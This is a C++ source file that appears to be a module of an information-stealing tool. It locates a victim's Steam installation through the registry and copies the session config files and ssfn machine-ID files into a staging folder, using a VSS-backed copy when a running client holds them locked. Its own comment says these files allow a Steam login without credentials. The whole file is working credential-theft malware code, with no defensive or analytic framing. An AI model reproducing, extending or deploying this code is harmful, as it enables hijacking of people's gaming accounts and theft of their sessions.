#include "collector.hpp"

// ---------- Steam ----------
//
// Full session: config/ dir (config.vdf, loginusers.vdf, SteamAppData.vdf,
// configstore) plus the ssfn* machine-ID files in the Steam root. ssfn +
// config together are what make a working Steam login without credentials.
// Root comes from the registry, not a guessed install path.

namespace {
constexpr uint64_t MAX_FILE = 32u * 1024u * 1024u;
constexpr uint64_t MAX_TOTAL = 256u * 1024u * 1024u;

fs::path steam_root() {
    wchar_t buf[1024]{};
    DWORD n = sizeof(buf);
    if (RegGetValueW(HKEY_CURRENT_USER, L"Software\\Valve\\Steam", L"SteamPath",
                     RRF_RT_REG_SZ, nullptr, buf, &n) == ERROR_SUCCESS) {
        std::string path = wstr_to_utf8(std::wstring(buf));
        // registry stores forward slashes
        std::replace(path.begin(), path.end(), '/', '\\');
        if (!path.empty()) return fs::path(path);
    }
    // fallback: standard install
    std::error_code ec;
    for (fs::path guess : {fs::path("C:\\Program Files (x86)\\Steam"),
                           fs::path("C:\\Program Files\\Steam")})
        if (fs::is_directory(guess, ec)) return guess;
    return {};
}

bool copy_one(const fs::path& src, const fs::path& dst, uint64_t& total) {
    std::error_code ec;
    uint64_t size = fs::file_size(src, ec);
    if (ec || size == 0 || size > MAX_FILE || total + size > MAX_TOTAL) return false;
    fs::create_directories(dst.parent_path(), ec);
    fs::copy_file(src, dst, fs::copy_options::overwrite_existing, ec);
    if (ec) {
        ec.clear();
        // locked by a running client: VSS-backed fallback
        if (!copy_live(src, dst)) return false;
    }
    total += size;
    return true;
}
}  // namespace

int collect_steam(const fs::path& stage) {
    try {
        fs::path root = steam_root();
        std::error_code ec;
        if (root.empty()) {
            logmsg("steam: no install found");
            return 0;
        }
        logmsg("steam: root " + root.string());
        fs::path out = stage / "extra" / "steam";
        uint64_t total = 0;
        int files = 0;

        // whole config dir
        fs::path config = root / "config";
        if (fs::is_directory(config, ec)) {
            for (fs::directory_iterator it(config, ec), end; it != end && !ec; it.increment(ec)) {
                std::error_code ec2;
                if (!it->is_regular_file(ec2)) continue;
                if (copy_one(it->path(), out / "config" / it->path().filename(), total)) ++files;
            }
        }

        // ssfn* machine-ID files live in the root
        for (fs::directory_iterator it(root, ec), end; it != end && !ec; it.increment(ec)) {
            std::error_code ec2;
            if (!it->is_regular_file(ec2)) continue;
            std::string name = lower(it->path().filename().string());
            if (name.rfind("ssfn", 0) != 0) continue;
            if (copy_one(it->path(), out / it->path().filename(), total)) ++files;
        }

        logmsg("steam: " + std::to_string(files) + " files, " +
               std::to_string(total / 1024) + " KB");
        return files;
    } catch (...) {
        logmsg("steam: failed");
        return 0;
    }
}
